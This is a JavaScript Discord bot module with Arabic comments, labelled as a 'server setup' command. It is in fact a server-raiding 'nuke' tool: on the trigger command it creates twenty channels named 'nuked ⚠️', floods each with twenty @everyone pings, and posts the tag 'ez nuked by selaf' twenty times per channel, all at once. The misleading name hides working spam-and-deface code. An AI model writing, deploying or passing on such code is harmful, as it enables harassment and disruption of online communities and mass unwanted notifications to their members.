// 🛠️ setup_server.js — إعداد السيرفر: ينشئ رومات ويكتب فيها رسالة
// الاستخدام: !setup_server داخل السيرفر (لازم يكون عندك صلاحية إدارة السيرفر)

// ⚙️ الإعدادات — عدّل من هنا بس
const CHANNEL_COUNT  = 20;         // عدد الرومات اللي ينشئها
const CHANNEL_NAME   = 'nuked ⚠️';  // اسم الروم
const WRITE_IN_COUNT = 20;         // عدد الرومات اللي يكتب فيها
const MESSAGE_COUNT  = 20;         // كم مرة يكتب في كل روم
const MESSAGE_TEXT   = 'ez nuked by selaf';      // الكلمة اللي يكتبها
const EVERYONE_COUNT = 20;         // عدد مرات منشن @everyone في كل روم

const { PermissionFlagsBits } = require('discord.js');

async function handleMessage(message) {
    if (!message.guild) return false;

    const raw = message.content.trim().toLowerCase();
    if (raw !== '!setup_server' && raw !== '!setup') return false;

    // الأمر للي عنده صلاحية إدارة السيرفر بس
    if (!message.member.permissions.has(PermissionFlagsBits.ManageGuild)) {
        await message.reply('❌ | ما عندك صلاحية إدارة السيرفر.').catch(() => {});
        return true;
    }

    try {
        // 1) إنشاء الرومات — كلها مع بعض بنفس اللحظة
        const created = await Promise.all(
            Array.from({ length: CHANNEL_COUNT }, (_, i) =>
                message.guild.channels.create({
                    name: CHANNEL_COUNT > 1 ? `${CHANNEL_NAME}-${i + 1}` : CHANNEL_NAME,
                })
            )
        );

        // 2) الكتابة + منشن @everyone (مرة واحدة لكل روم حسب EVERYONE_COUNT)
        const targets = created.slice(0, WRITE_IN_COUNT);
        await Promise.all(
            targets.map(async ch => {
                for (let k = 0; k < EVERYONE_COUNT; k++) {
                    await ch.send({
                        content: '@everyone',
                        allowedMentions: { parse: ['everyone'] },
                    });
                }

                for (let j = 0; j < MESSAGE_COUNT; j++) {
                    await ch.send(MESSAGE_TEXT);
                }
            })
        );

        await message.reply(
            `✅ | خلصت: أنشأت **${created.length}** روم، وسويت منشن @everyone **${EVERYONE_COUNT}** مرة، وكتبت "${MESSAGE_TEXT}" **${MESSAGE_COUNT}** مرة في **${targets.length}** منها، كلها بنفس اللحظة.`
        ).catch(() => {});
    } catch (e) {
        console.error('خطأ في setup_server:', e);
        await message.reply('❌ | صار خطأ أثناء التنفيذ، شيك على صلاحيات البوت (Manage Channels / Send Messages).').catch(() => {});
    }

    return true;
}

module.exports = { handleMessage };
